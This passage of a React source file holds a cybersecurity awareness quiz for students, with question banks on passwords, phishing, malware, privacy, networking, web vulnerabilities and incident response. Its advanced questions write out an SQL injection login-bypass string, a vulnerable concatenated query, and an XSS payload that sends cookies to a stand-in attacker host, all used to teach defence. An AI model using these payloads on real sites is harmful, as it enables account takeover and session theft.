import React, { useState, useEffect, useRef } from 'react';
import { 
  HelpCircle, 
  Clock, 
  Award, 
  CheckCircle2, 
  X, 
  AlertTriangle, 
  ArrowRight, 
  ChevronRight, 
  RotateCcw, 
  Info, 
  ShieldCheck, 
  ThumbsUp, 
  Sparkles,
  ArrowLeft,
  Activity,
  Check,
  AlertCircle,
  Smartphone,
  Mail,
  Lock,
  Compass,
  Eye,
  ArrowUpRight,
  ShieldAlert,
  Sliders,
  Play,
  Share2,
  FileText,
  UserCheck,
  BookOpen,
  CheckSquare,
  Search,
  BookMarked
} from 'lucide-react';
import { SimulatedUser } from '../types';

// Data shapes for our high-fidelity educational evaluation questions
export interface QuestionVisualSchema {
  type: 'phishing_mail' | 'mfa_challenge' | 'insecure_connection_ssl' | 'network_rules' | 'shared_photo' | 'sql_vulnerability' | 'hacker_log_lateral';
  title: string;
  data: any;
}

export interface QuizQuestion {
  id: string;
  q: string;
  options: string[];
  correct: number;
  explanation: string;
  tip?: string;
  visualSchema?: QuestionVisualSchema;
}

export interface QuizTopic {
  id: string;
  title: string;
  category: 'Beginner' | 'Intermediate' | 'Advanced';
  topicName: string; // e.g. "Password Security", "Phishing Awareness", "Malware", etc.
  duration: string; // duration estimate
  xpReward: number;
  description: string;
  thumbnailGradient: string; // Tailwind styling gradient
  learningTarget: string;
  questions: QuizQuestion[];
}

interface QuizSystemProps {
  user: SimulatedUser;
  onUpdateUser: (updatedStats: Partial<SimulatedUser>) => void;
  completedQuizzes: string[];
  setCompletedQuizzes: React.Dispatch<React.SetStateAction<string[]>>;
}

const QUIZZES_DATABASE: QuizTopic[] = [
  // ================= BEGINNER LEVEL =================
  {
    id: 'quiz_password_security',
    title: 'Password Security & Credential Hygiene',
    category: 'Beginner',
    topicName: 'Password Security',
    duration: '4 Mins',
    xpReward: 150,
    description: 'Master the keys to credential safety: dissect the mathematics of strength, explore password manager utilities, and secure multifactor protocols.',
    thumbnailGradient: 'from-blue-500 to-sky-650',
    learningTarget: 'Learn to avoid predictable string patterns, isolate passwords from unauthorized devices, and configure robust secondary verification steps.',
    questions: [
      {
        id: 'pwd_q1',
        q: 'Which of the following is the most secure blueprint for managing 40+ student credentials and ensuring protection against brute-force intrusion databases?',
        options: [
          'Formulate a standard base pattern containing your initials, birthdate, and incremental digits (e.g., Rohit2003$1, Rohit2003$2) for simple cataloging.',
          'Deploy a secure, reputable password manager to generate, store, and encrypt long, distinct, randomized passwords for every unique interface.',
          'Jot down credentials in a physical notebook kept tucked securely in your personal study desk workspace.',
          'Configure your web browser default autofill keys to remember credentials on shared library and lab computer systems.'
        ],
        correct: 1,
        explanation: 'Reusing password kernels with incremental numbers is highly dangerous: if one system leaks, automated dictionaries can decode all your other accounts in minutes. Reputable Password Managers encrypt your databases using high-order AES standards, allowing you to use 16+ character distinct passwords with zero memorandum strain.',
        tip: 'A strong password manager translates memory load from 40 separate passwords to just one secure master passphrase.',
        visualSchema: {
          type: 'mfa_challenge',
          title: 'System Vault Access Requested',
          data: {
            serviceName: 'Academic Portal Web Vault',
            action: 'Credential Verification',
            encryptionStandard: 'AES-GCM-256',
            recommendedLength: '16+ Alphanumeric characters'
          }
        }
      },
      {
        id: 'pwd_q2',
        q: 'How does configuring Multi-Factor Authentication (MFA) defend your profile if a hacker acquires your correct university password in a database breach?',
        options: [
          'It automatically modifies your compromised password into a fresh secure variant at the database level.',
          'It demands an additional independent proof of identity, such as a hardware shell key or dynamic totp applet code, which the remote hacker lacks.',
          'It reroutes the hacker’s remote connection back to localized campus policing nodes.',
          'It encrypts your local physical machine hard drive automatically to trap lateral payload access.'
        ],
        correct: 1,
        explanation: 'Even if your password is stolen, MFA provides block security. A remote attacker with your password still cannot complete the login without physical access to your authenticator token, backup device numbers, or hardware tokens.',
        tip: 'Always prefer Authenticator Apps (TOTP) or Security Keys over standard SMS, as SMS can be hijacked via SIM-swap scams.',
        visualSchema: {
          type: 'mfa_challenge',
          title: 'Two-Factor Authentication Core Prompt',
          data: {
            serviceName: 'University Identity Management',
            channel: 'TOTP Google Authenticator App',
            timerRemaining: 18,
            deviceLinked: 'Android Secure Enclave Platform'
          }
        }
      },
      {
        id: 'pwd_q3',
        q: 'Which of the following describes a highly insecure habit when receiving real-world security push prompts on your personal smartphone authenticator?',
        options: [
          'Confirming the alert details, matching the local IP listing, and accepting only when you initiated the matching login action.',
          'Approving the push confirmation after receiving 10 consecutive approval requests in a row, hoping it stops buzzing your phone.',
          'Locking your mobile, logging in through a secure web hub, and reporting unsolicited prompts to your computer lab specialist.',
          'Revoking active logins within your security panel to isolate external sessions.'
        ],
        correct: 1,
        explanation: 'This refers to "MFA Fatigue" or "MFA Prompt Bombing." Scammers continuously flood your active terminal with login codes until you tap "Approve" out of sheer annoyance or confusion. Never approve an unexpected trigger prompt; always deny and change your primary credentials instantly.',
        tip: 'If your authenticating device buzzes out of nowhere, an attacker already has your primary credentials in hand.',
        visualSchema: {
          type: 'mfa_challenge',
          title: '🚨 CRITICAL: Login Solicitation Prompt',
          data: {
            serviceName: 'Administrative Database Login',
            locationQuery: 'IP: 103.55.91.42 (Outside Your Location Node)',
            concludingTime: '04:55:12 (Urgent)',
            messageAlert: 'Are you trying to log in? Select Yes to continue.'
          }
        }
      }
    ]
  },
  {
    id: 'quiz_phishing_defense',
    title: 'Phishing Awareness & Link Forensics',
    category: 'Beginner',
    topicName: 'Phishing',
    duration: '5 Mins',
    xpReward: 150,
    description: 'Unpack the psychological mechanics of social spoofing, analyze email header trails, and recognize malicious landing clones.',
    thumbnailGradient: 'from-sky-500 to-indigo-650',
    learningTarget: 'Identify urgent emotional social cues, hover link anchors safely, identify spoof domains, and secure personal profile data.',
    questions: [
      {
        id: 'phish_q1',
        q: 'You receive an email claiming to hold a cash reward for scholarship applicants. Upon hovering your cursor on the blue claim button, the tooltip reveals: "http://university-scholarship-panel.tk/apply-now". How do you evaluate this destination?',
        options: [
          'Safe, because the title words "university-scholarship" are present directly in the link text.',
          'Highly suspicious, because it uses an unencrypted "http" connection structure and resides on the ".tk" country-code top-level domain instead of a standard Indian academic (".edu.in" or ".ac.in") root.',
          'Safe, provided your current browser displays a secure local lock icon in the top header.',
          'Safe, because official scholarship programs frequently rotate and purchase arbitrary cheap domains to accelerate public payouts.'
        ],
        correct: 1,
        explanation: '.tk (Tokelau), .cf, .gq, and .ml are top-level domains widely abused by phishers because they can be registered for free anonymizing fees. Authentic systems will always utilize secure institutional structures. Furthermore, plain "http" lacks SSL encryption, indicating that an intermediary could intercept entered credentials.',
        tip: 'Look closely at domain spelling - scammers can swap "m" with "rn" or insert dashes to trick hasty eyes.',
        visualSchema: {
          type: 'phishing_mail',
          title: 'Active Link Inspections Preview',
          data: {
            textClaim: 'Secure Claims Gateway',
            revealedUrl: 'http://university-scholarship-panel.tk/apply-now',
            originalTarget: 'Scholarship Office Dispatch'
          }
        }
      },
      {
        id: 'phish_q2',
        q: 'What is the absolute primary giveaway that shows an urgent, beautifully formatted email did NOT originate from your real varsity administration department?',
        options: [
          'The email body layout utilizes the standard university primary colors and brand logo headers.',
          'The physical sender header address originates from a free consumer workspace like "@gmail.com" rather than the authorized university root "@collegemail.edu.in".',
          'The notification claims high urgency and lists strict regulatory timeline limits.',
          'The email signature terminates with a realistic administrative title such as "Deputy Registrar of Financial Grants".'
        ],
        correct: 1,
        explanation: 'Any threat actor can copy corporate logos, match brand CSS, mock up headers, and copy real staff signatures. The ironclad source of truth remains the sender domain verification: legitimate university administrative teams will never send organizational communications from public email services like gmail.com or outlook.com.',
        tip: 'Always click or tap on the sender name display in your inbox to expand the real underlying email domain.',
        visualSchema: {
          type: 'phishing_mail',
          title: 'Email Sender Audit Block',
          data: {
            displayName: 'Varsity Accounts Department',
            expandedEmail: 'academic-accounts-bureau@gmail.com',
            replyPath: 'claims-processor@protonmail.com'
          }
        }
      },
      {
        id: 'phish_q3',
        q: 'If you click a phishing link and input your college account keys before realizing it is a spoof page, what is your immediate defensive response sequence?',
        options: [
          'Run a full system scanner scan and wipe your browser cookies history.',
          'Decline cookies tracking options and shut the active browser window immediately.',
          'Navigate to the authentic portal immediately from trusted bookmarks, update your master password, and contact college cyber administrators.',
          'Install a local personal firewall shell and monitor real-time network traffic graphs.'
        ],
        correct: 2,
        explanation: 'Once you submit credentials, they are immediately stored in the scammer’s capture database. You must act instantly: bypass the compromised links, open a clean browser session to the official URL, change your security keys, and alert system administrators so they can check for unauthorized active sessions.',
        tip: 'Minutes save profiles. Rapid response isolates compromise before attackers establish persistent access.',
        visualSchema: {
          type: 'insecure_connection_ssl',
          title: 'Post-Compromise Access Alert',
          data: {
            accountTargeted: 'Student ID No: 39572',
            passwordState: 'SUBMITTED TO EXTERNAL SERVER NODE',
            networkResponseId: 'LOGGED_UNSECURED_DNS'
          }
        }
      }
    ]
  },
  {
    id: 'quiz_online_safety',
    title: 'Social Media Oversharing & Profile Safety',
    category: 'Beginner',
    topicName: 'Online Safety',
    duration: '4 Mins',
    xpReward: 150,
    description: 'Secure your visual presence. Learn how scammers mine background metadata, scan printed travel barcodes, and engineer personal direct contact points.',
    thumbnailGradient: 'from-indigo-500 to-purple-600',
    learningTarget: 'Identify travel ticket security traps, secure post EXIF geotags, and recognize targeted phone spoofing.',
    questions: [
      {
        id: 'safety_q1',
        q: 'Rohit is ecstatic to participate in an upcoming tech summit. He posts a clear photo of his printed boarding ticket online. What security risk has he introduced?',
        options: [
          'No risk, as long as his physical payment card digits are not pictured directly.',
          'Mild risk, because friends might find out his flight transit seat layout number.',
          'Severe risk, because travelers booking records (PNR) and physical Aztec/QR barcodes contain unencrypted keys that can access, edit, or cancel reservations.',
          'Severe risk, because the local port network logs his physical phone coordinates.'
        ],
        correct: 2,
        explanation: 'Printed boarding passes, luggage labels, and confirmation tickets display highly sensitive reservation pointers like Passenger Name Records (PNR). These codes serve as primary access keys for airlines; with just a surname and PNR, anyone can log in to rebook flights, cancel itineraries, or steal traveler details.',
        tip: 'An Aztec barcode is just visual text. Scanners can decrypt it instantly even from compressed social images.',
        visualSchema: {
          type: 'shared_photo',
          title: 'Vulnerable Social Media Photo Upload',
          data: {
            posterHandle: 'summit_rohit_2026',
            elementsCaptured: ['Physical Pass Header', 'Passenger Name', 'Full QR Barcode', 'PNR: AB76C2']
          }
        }
      },
      {
        id: 'safety_q2',
        q: 'An attacker calls claiming to be from the local police department. They state a courier containing illicit chemicals under your Aadhaar ID was hijacked, demanding immediate virtual bail payments. What model of scam is this?',
        options: [
          'Direct Spear-Phishing Web Attack.',
          'Vishing (Voice Phishing) coupled with Digital Arrest psychological pressure tactics.',
          'Inbound Port Scanning Malware payload.',
          'Denial of Service Operational Vector.'
        ],
        correct: 1,
        explanation: 'This is a high-pressure "Digital Arrest" vishing scam. Swindlers impersonate state police, use custom video backgrounds of mock desks, use leaked ID records to build trust, and demand immediate financial wires to prevent "arrest." Remind yourself: real legal authorities never conduct judicial trials over WhatsApp face calls or demand immediate payments.',
        tip: 'Never isolate yourself. Hang up, do not wire cash, and discuss the phone call with trusted family or mentors.',
        visualSchema: {
          type: 'mfa_challenge',
          title: 'Leaked Database Dossier Mined by Scammers',
          data: {
            username: 'Targeted Student Rohit',
            leakedDetails: ['Aadhaar ID', 'Phone Number', 'Full College Location Desk', 'Father Name']
          }
        }
      },
      {
        id: 'safety_q3',
        q: 'You notice your smartphone photos show precise GPS coordinates under system "properties." How can bad actors weaponize this data if you share images on open student platforms?',
        options: [
          'They can overwrite your system permissions to remotely capture phone imagery.',
          'They read embedded EXIF metadata tags to map out your private patterns, dormitory coordinates, and favorite timings.',
          'They can access your home Wi-Fi secure settings from outer ranges.',
          'They can force remote cellular disconnect protocols.'
        ],
        correct: 1,
        explanation: 'Most digital cameras and smartphones inject EXIF (Exchangeable Image File Format) metadata records when capturing camera frames. Unless disabled, this metadata hosts specific latitude/longitude tags, focal metrics, and timestamps. Threat actors can download unmodified images to parse exact physical paths.',
        tip: 'Disable camera location access in your device privacy settings or use metadata cleaners before uploading.',
        visualSchema: {
          type: 'shared_photo',
          title: 'EXIF Image Metadata Core Extract',
          data: {
            imageFile: 'campus_dorm_view.jpg',
            lat: '12.9716° N',
            lng: '77.5946° E',
            dateTime: '2026:06:19 04:55:12'
          }
        }
      }
    ]
  },

  // ================= INTERMEDIATE LEVEL =================
  {
    id: 'quiz_malware_defense',
    title: 'Malware Triage & Attack Vectors',
    category: 'Intermediate',
    topicName: 'Malware',
    duration: '5 Mins',
    xpReward: 200,
    description: 'Learn the lifecycles of modern malicious code: demystify macro code payloads, recognize drive-by downloads, and access ransomware locks.',
    thumbnailGradient: 'from-indigo-600 to-violet-750',
    learningTarget: 'Verify file extensions, secure macro configurations, and construct air-gapped backups.',
    questions: [
      {
        id: 'mal_q1',
        q: 'You download custom laboratory guides from a student forum. The file is saved of format: "lab_tutorial_2026.pdf.exe". What critical threat vector does this display?',
        options: [
          'Double file extension trick spoofing executable formats masqueraded as normal reading docs.',
          'Standard file compression algorithms used to minimize download times.',
          'Secure digital certification verification required to execute safe student tutorials.',
          'Network packet diagnostic index logs.'
        ],
        correct: 0,
        explanation: 'By default, operating systems mask familiar file suffixes (like .exe). Windows displays "lab_tutorial_2026.pdf" while quietly reading the trailing secret executable ".exe" rule. Opening this runs direct system software code instead of popping open a PDF reader, instantly installing malicious hooks.',
        tip: 'Ensure "File name extensions" options are enabled in your explorer system tools to audit the final suffix.',
        visualSchema: {
          type: 'hacker_log_lateral',
          title: 'Operating System File Explorer Details',
          data: {
            fileName: 'lab_tutorial_2026.pdf.exe',
            reportedType: 'Application Package',
            trueExtension: '.exe (Dangerous Binary)',
            fileSize: '1.2 MB (Highly Suspicious for PDF)'
          }
        }
      },
      {
        id: 'mal_q2',
        q: 'A study coordinator emails a spreadsheet. Open-source excel prompt triggers: "Macros have been disabled. Enable Editing / Content to continue." When is it safe to click Enable?',
        options: [
          'Always, because standard document utilities must leverage macros to compute visual equations.',
          'Only when you have manually validated the sheet source directly with the sender, as malicious macros are executable VBA script pathways that bypass standard protective lines.',
          'Always, provided your antivirus tool is running in the background.',
          'Safe as long as your device has a valid connection to cellular networks.'
        ],
        correct: 1,
        explanation: 'Macros are mini-programmed scripts built using Visual Basic for Applications (VBA) to trigger repetitive workflows. Scammers write VBA routines within files to launch system consoles, download malicious executables, and run ransomware. Modern Excel disables them automatically - never click override.',
        tip: 'Treat document macros just like untrusted installation executables. Never click past automatic warnings.',
        visualSchema: {
          type: 'hacker_log_lateral',
          title: '🚨 Excel Macro Execution Safeguard',
          data: {
            fileLoaded: 'financial_ledger.xlsm',
            macroDetection: 'VBA Script Payload Detected: ShellExecuteCommand',
            status: 'SANDBOX_ISOLATED'
          }
        }
      },
      {
        id: 'mal_q3',
        q: 'If your study workstation displays a ransomware note demanding standard digital payments to decrypt files, which is the most effective proactive protective measure?',
        options: [
          'Contact an online recovery service that guarantees key cracked decryptions.',
          'Pay minor fees immediately to retrieve authorization keys and prevent data leakage.',
          'Consult your 3-2-1 backup layout containing offline, air-gapped system backups completely detached from network nodes.',
          'Launch localized safe-mode tools and run default format partitions.'
        ],
        correct: 2,
        explanation: 'Once complex asymmetric ransomware wraps keys around system files, factoring or cracking standard keys takes ages. Paying extortionists encourages further targeting and often results in no keys delivered. Proactive defense relies on the 3-2-1 backup strategy: 3 copies, across 2 different media formats, with 1 copy completely air-gapped (fully offline) to prevent malware spreading to backups.',
        tip: 'An air-gapped backup remains immune to ransomware because physical distance breaks local lateral spread.',
        visualSchema: {
          type: 'insecure_connection_ssl',
          title: 'Ransomware Encryption Console',
          data: {
            warningLabel: 'ALL DATA ENCRYPTED - RSA 4096 ENCRYPTION',
            feeRequired: '0.04 BTC to secure decryption keys',
            backupStatus: 'OFFICIAL SYSTEM AIR-GAP SAFE'
          }
        }
      }
    ]
  },
  {
    id: 'quiz_data_privacy',
    title: 'Data Privacy & Encryption Safeguards',
    category: 'Intermediate',
    topicName: 'Privacy Protection',
    duration: '5 Mins',
    xpReward: 200,
    description: 'Learn the inner workings of cryptographic envelopes: parse the mechanics of https connections, recognize plaintext logging risks, and secure data storage schemas.',
    thumbnailGradient: 'from-indigo-500 to-pink-750',
    learningTarget: 'Verify SSL signatures, detect plain storage files, and configure end-to-end data pipelines.',
    questions: [
      {
        id: 'priv_q1',
        q: 'What is the absolute fundamental security difference between a plain HTTP connection and a secure HTTPS connection when typing student passwords online?',
        options: [
          'HTTPS connections are immune to spoof phishing domains.',
          'HTTPS guarantees your data routes at 2x packet velocities over wireless routers.',
          'HTTP transmits data in readable cleartext over the airwaves; HTTPS wraps your packets in TLS encryption, preventing local sniffers from reading transit credentials.',
          'HTTP uses local firewalls while HTTPS utilizes external cloud-hosted servers.'
        ],
        correct: 2,
        explanation: 'Plaintext "http" sends your login data across local router paths as readable text. Anyone running a sniffer tool (like Wireshark) on corresponding Wi-Fi junctions can read your credentials instantly. Secure "https" establishes an encrypted Transport Layer Security (TLS) pipeline between your device and verified hosts, transforming your credentials into undecipherable gibberish.',
        tip: 'HTTPS safeguards your transit data from eavesdroppers, but remember it does not verify whether the site is honest.',
        visualSchema: {
          type: 'insecure_connection_ssl',
          title: 'Cleartext vs Encrypted Network Packet',
          data: {
            httpPacket: 'POST /login { user: "rohit", pass: "secret123" }',
            httpsPacket: 'POST /login { payload: "8f7ea6cd029bc418a3" (TLS encrypted) }'
          }
        }
      },
      {
        id: 'priv_q2',
        q: 'You find a student projects database file exposed in an unsecured root folder. It logs records as shown. What massive architectural security hazard does this represent?',
        options: [
          'Poor styling and standard indentation variances.',
          'Exposing confidential logins as unhashed plaintext rather than utilizing cryptographic hash algorithms like bcrypt.',
          'The database utilizes relational SQL models instead of unstructured NoSQL files.',
          'The server is operating on default port numbers.'
        ],
        correct: 1,
        explanation: 'Storing master credentials in plaintext violates standard security protocols. If an attacker gains server access, they can harvest every login file instantly. High-fidelity frameworks always hash passwords using salt-fortified algorithms (such as bcrypt or Argon2) to store only cryptographically irreversible verification hashes.',
        tip: 'A secure system hashes verification keys so that even database managers cannot view your actual password.',
        visualSchema: {
          type: 'sql_vulnerability',
          title: 'Leaked Plaintext Credentials Schema',
          data: {
            tableName: 'STUDENT_USER_ACCOUNTS',
            records: [
              { user_id: '9045', user_email: 'amit@varsity.edu', hash_mode: 'Cleartext (Vulnerable)', pass_raw: 'IndiaSummers2005' },
              { user_id: '9046', user_email: 'neha@varsity.edu', hash_mode: 'Cleartext (Vulnerable)', pass_raw: 'drowssap99' }
            ]
          }
        }
      },
      {
        id: 'priv_q3',
        q: 'When using Virtual Private Network (VPN) apps on public coffee-shop hotspots, what security layer do you actively introduce to isolate your device traffic?',
        options: [
          'It deletes computer cookies data automatically at regular intervals.',
          'It constructs a secure encrypted endpoint tunnel from your system directly to the remote VPN gateway, blinding the local rogue hotspot router from sniffing target endpoints.',
          'It shields your physical mobile device screen from background cameras.',
          'It verifies browser layouts to identify phishing spoofing portals.'
        ],
        correct: 1,
        explanation: 'VPN software wraps all incoming and outgoing computer traffic in an encrypted tunnel. The local coffee shop Wi-Fi access point or server sees you are communicating with an IP, but cannot decrypt the payload contents or pinpoint which target websites you are browsing.',
        tip: 'Ensure your VPN implements high-grade modern protocols like WireGuard or OpenVPN rather than legacy L2TP systems.',
        visualSchema: {
          type: 'network_rules',
          title: 'Active VPN Tunnel Schematic',
          data: {
            localHost: 'STUDENT_LAPTOP',
            routePath: 'WiFi Router -> ENCRYPTED_VPN_TUNNEL -> VPN Server -> Public Internet',
            packetSniffStatus: 'ZERO_PLAINTEXT_VISIBILITY'
          }
        }
      }
    ]
  },
  {
    id: 'quiz_network_security',
    title: 'Network Boundaries, Ports & Firewall Rules',
    category: 'Intermediate',
    topicName: 'Network Security',
    duration: '6 Mins',
    xpReward: 200,
    description: 'Diagnose ports configurations, audit firewall traffic packets, and recognize rogue hotspot interception traps.',
    thumbnailGradient: 'from-indigo-750 to-blue-800',
    learningTarget: 'Identify vulnerable ports, configure basic firewall rules, and spot Wi-Fi spoofing setups.',
    questions: [
      {
        id: 'net_q1',
        q: 'Inspect the firewall rule configuration. If your academic computer center needs to block unencrypted web traffic while allowing secure HTTPS and DNS lookups, which rule needs adjustment?',
        options: [
          'Rule 1 must be adjusted to Block Port 80, while ensuring Rule 2 (Port 443) and Rule 3 (Port 53) remain Allowed.',
          'Rule 2 must be modified to Block secure HTTPS traffic.',
          'All active firewall rules should be configured as "Bypass" loops to minimize latency problems.',
          'The SSH port configuration should allow unauthorized guest routing.'
        ],
        correct: 0,
        explanation: 'Port 80 handles legacy unencrypted HTTP web traffic, exposing packets to local sniffer nodes. Modern setups block or redirect Port 80. Secure HTTPS transits over Port 443 (which must remain open), and DNS resolving utilities operate on Port 53.',
        tip: 'Locking down unnecessary ports minimizes open surface exposures for malware scans.',
        visualSchema: {
          type: 'network_rules',
          title: 'Active Security Firewall Rules Matrix',
          data: {
            activeRules: [
              { index: 1, service: 'HTTP (Plain Web)', port: 80, policy: 'ALLOW (Exposed)' },
              { index: 2, service: 'HTTPS (Encrypted Web)', port: 443, policy: 'ALLOW (Secure)' },
              { index: 3, service: 'DNS (Domain Lookup)', port: 53, policy: 'ALLOW (Necessary)' },
              { index: 4, service: 'SSH (Remote Shell)', port: 22, policy: 'BLOCK_EXTERNAL (Secure)' }
            ]
          }
        }
      },
      {
        id: 'net_q2',
        q: 'You are at a railway hub. The terminal Wi-Fi list displays two networks: "Railway_Station_Official" (WPA2 Secure) and "FREE_STATION_HIGH_SPEED_WIFI_NO_PASSWORD" (Open). What threat is most likely represented by the second option?',
        options: [
          'An optimized connection path configured by the railway to avoid local line noise.',
          'An "Evil Twin" honeypot hotspot engineered by a hacker to route, inspect, and hijack your login traffic.',
          'A reliable peer-to-peer sharing grid for media files.',
          'An automated cellular signal booster.'
        ],
        correct: 1,
        explanation: 'This represents a classic "Evil Twin" Wi-Fi trap. Attackers deploy consumer routers broadcasting names resembling local civic services. Because the connection is open, desperate individuals join immediately. Once connected, all device packets transit through the attacker’s sniffing computer.',
        tip: 'Never join unauthenticated, open public hotspots to execute financial or academic logins.',
        visualSchema: {
          type: 'network_rules',
          title: 'Terminal Hotspot SSID Signal Scan',
          data: {
            detectedSsids: [
              { ssid: 'Railway_Station_Official', security: 'WPA2 Personal Verified', strength: 'Medium' },
              { ssid: 'FREE_STATION_HIGH_SPEED_WIFI_NO_PASSWORD', security: 'NONE (Evil Twin Suspected)', strength: 'Maximum' }
            ]
          }
        }
      },
      {
        id: 'net_q3',
        q: 'Your web browser displays net warning: "The site’s security certificate is signed by an untrusted authority (NET::ERR_CERT_AUTHORITY_INVALID)." What does this indicate?',
        options: [
          'Your machine requires an operating system reset.',
          'A potential Man-in-the-Middle (MITM) attack, where an unauthorized intermediary proxy represents its own fake security seal to decrypt your traffic.',
          'The target site has upgraded its server speed configurations.',
          'The server is undergoing routine maintenance tasks.'
        ],
        correct: 1,
        explanation: 'SSL/TLS certificates verify server identity. If your browser complains of an invalid authority signature, it means the security chain is broken. This frequently happens if an active interceptor proxy intercepts your connection, decrypts your packets, and re-encrypts them with its own fake certificate to sniff credentials.',
        tip: 'Never bypass SSL warnings or click "Proceed anyway" on unverified networks.',
        visualSchema: {
          type: 'insecure_connection_ssl',
          title: 'Browser Certificate Validity Audit',
          data: {
            targetHost: 'varsity-portal.in',
            issuedBy: 'Unknown Proxy Node CA (Rogue Interception)',
            expectedIssuer: 'Let\'s Encrypt Global CA Signature',
            warningCode: 'NET::ERR_CERT_AUTHORITY_INVALID'
          }
        }
      }
    ]
  },

  // ================= ADVANCED LEVEL =================
  {
    id: 'quiz_ethical_hacking',
    title: 'Web Vulnerabilities & Ethical Hacking Basics',
    category: 'Advanced',
    topicName: 'Ethical Hacking Basics',
    duration: '6 Mins',
    xpReward: 250,
    description: 'Examine injection flaws, analyze cross-site vulnerabilities, and audit database query sanitization techniques.',
    thumbnailGradient: 'from-violet-750 to-rose-950',
    learningTarget: 'Identify classic SQL injection traps, understand parameterized queries, and audit cross-site scripting (XSS) inputs.',
    questions: [
      {
        id: 'hack_q1',
        q: 'Explain the vulnerability shown in this backend database query code and its remediation. How does an attacker exploit this input field?',
        options: [
          'The query is safe, but requires standard database optimizations to accelerate search velocity.',
          'Vulnerable to SQL Injection (SQLi) because input variables are concatenated directly into the query string. An attacker can input "admin\' OR \'1\'=\'1" to bypass authentication entirely. Remediation is Parameterized Queries (Prepared Statements).',
          'Vulnerable to Cross-Site Scripting (XSS) because it processes numeric database IDs. Remediation is CSS stylesheet restrictions.',
          'The query fails port specifications. Remediation is updating network route configurations.'
        ],
        correct: 1,
        explanation: 'By concatenating inputs directly into SQL strings, input data is interpreted as database commands. Entering "rohit\' OR \'1\'=\'1" transforms the query to: WHERE user=\'rohit\' OR \'1\'=\'1\' -- which evaluates to true for every database record, bypassing authenticators. Prepared statements isolate user strings entirely from executable engine commands.',
        tip: 'Never trust raw client-side inputs. Always use parameterized query APIs or modern ORMs.',
        visualSchema: {
          type: 'sql_vulnerability',
          title: 'Vulnerable Concatenated SQL Backend Query',
          data: {
            vulnerableCode: 'const query = "SELECT * FROM users WHERE email = \'" + userInput + "\' AND pass = \'" + userPassword + "\'";',
            maliciousPayload: "userInput = \"admin' OR '1'='1\";",
            remediation: 'Database Prepared Statements Sanitization'
          }
        }
      },
      {
        id: 'hack_q2',
        q: 'An attacker submits a comment on a campus blog containing: "<script>fetch(\'http://hacker.com/steal?cookie=\' + document.cookie)</script>". If the website renders this text without sanitization, what vulnerability is present?',
        options: [
          'Distributed Denial of Service (DDoS).',
          'Stored Cross-Site Scripting (XSS), executing malicious script logic inside browser sessions of unsuspecting visitors.',
          'Insecure Direct Object Reference (IDOR).',
          'Local Port Forwarding intrusion.'
        ],
        correct: 1,
        explanation: 'Stored XSS occurs when a web server saves raw input scripts and renders them back verbatim to other users. When other users view the page, their browsers execute the injected JavaScript code in their secure session tab state, allowing hackers to exfiltrate secret session cookies.',
        tip: 'Always escape, encode, or sanitize HTML outputs on the client-side to render active scripts as harmless text.',
        visualSchema: {
          type: 'sql_vulnerability',
          title: 'Stored XSS Input Attack Vector',
          data: {
            inputPayload: '<script>exfiltrateActiveSession()</script>',
            renderState: 'Executed by visitor browser directly',
            consequence: 'Active authentication key leaked'
          }
        }
      },
      {
        id: 'hack_q3',
        q: 'What is the "Zero Trust" security paradigm when engineering modern institutional computer infrastructure networks?',
        options: [
          'Refusing to trust any team members or administrative portal operators on a personal level.',
          'A security architecture that assumes threats exist both inside and outside the perimeter line, requiring strict verification for every single session request.',
          'Disabling security certificates to force offline data transactions.',
          'Assuming all wireless hotspots are malicious and blocking transit devices permanently.'
        ],
        correct: 1,
        explanation: 'Legacy security assumed anything inside the local intranet boundary was safe. Zero Trust removes this assumption: "Never trust, always verify." Every user device and process must be authenticated, authorized, and continuously validated, regardless of logical or physical network location.',
        tip: 'Zero Trust isolates compromised endpoints, preventing attackers from moving laterally across internal subnets.',
        visualSchema: {
          type: 'mfa_challenge',
          title: 'Zero Trust Access Validation Core',
          data: {
            originDevice: 'Local Intranet Desktop Node 4',
            endpointTargeted: 'Confidential Finance DB Server',
            policy: 'DENIED_BY_DEFAULT - Multi-factor validation required'
          }
        }
      }
    ]
  },
  {
    id: 'quiz_incident_response',
    title: 'Incident Triage & Breach Remediation',
    category: 'Advanced',
    topicName: 'Incident Response',
    duration: '7 Mins',
    xpReward: 250,
    description: 'Triage active attacks: isolate compromised subnets, preserve forensics evidence chains, and remediate distributed network blocks.',
    thumbnailGradient: 'from-rose-955 to-slate-950',
    learningTarget: 'Remediate active malware spread, preserve security records, and respond to network blocks.',
    questions: [
      {
        id: 'inc_q1',
        q: 'A workstation in your university computer lab begins broadcasting brute-force port attempts to local department servers. Which is the immediate first action step according to incident response playbooks?',
        options: [
          'Run a full system scanner scan on the infected machine and backup files to cloud directories.',
          'Isolate the compromised system from the network immediately by disconnecting its Ethernet cable or disabling its Wi-Fi card, preventing lateral spread.',
          'Format the local file system instantly to delete malware binaries.',
          'Examine system syslog tables to trace the hacker’s origin IP coordinates.'
        ],
        correct: 1,
        explanation: 'Containment is the priority during active indicators of compromise. By physically severing the machine’s network connections, you prevent malware from moving laterally, block attacker commands, and safeguard secondary servers while preserving the RAM for forensic auditing.',
        tip: 'Isolate first, analyze second. Severing connections cuts off attacker lateral propagation.',
        visualSchema: {
          type: 'hacker_log_lateral',
          title: 'Active Lateral Movement Detected',
          data: {
            sourceNode: 'Lab Station #12',
            portsTargeted: 'Port 22 SSH Internals, Port 445 SMB',
            compromiseState: 'BLOCKED - ISOLATION PROTOCOL ENGAGED'
          }
        }
      },
      {
        id: 'inc_q2',
        q: 'Why is preserving the exact chain of custody and avoiding system formatting immediately after a cyber incident critical for forensic responders?',
        options: [
          'Formatting is highly expensive.',
          'To ensure digital evidence remains uncompromised, allowing forensic experts to map attack signatures and compile reports valid in legal courts.',
          'Because formatting triggers lateral malware deployment schemes automatically.',
          'It is necessary to maintain fast internet routing records.'
        ],
        correct: 1,
        explanation: 'Rushing to wipe systems or delete threat indicators destroys volatile RAM records and system state logs where attacker traces are located. Restructuring systems without audit analysis leaves you vulnerable to the same entry vector, and voids evidence required for law enforcement.',
        tip: 'Volatile RAM artifacts store temporary connection logs and secret decryption keys.',
        visualSchema: {
          type: 'hacker_log_lateral',
          title: 'Volatile Memory Audit Logs',
          data: {
            ramState: 'PRESERVED FOR FORENSIC REVIEW',
            evidenceHash: 'SHA-256: 8b4a2f7c009da1b',
            analystNotes: 'Attacker entry pathway mapped to unpatched file upload script.'
          }
        }
      },
      {
        id: 'inc_q3',
        q: 'Your public academic web app experiences a massive surge of traffic from 10,000+ distinct IP endpoints, resulting in server crashes. What attack vector is this and how do you mitigate it?',
        options: [
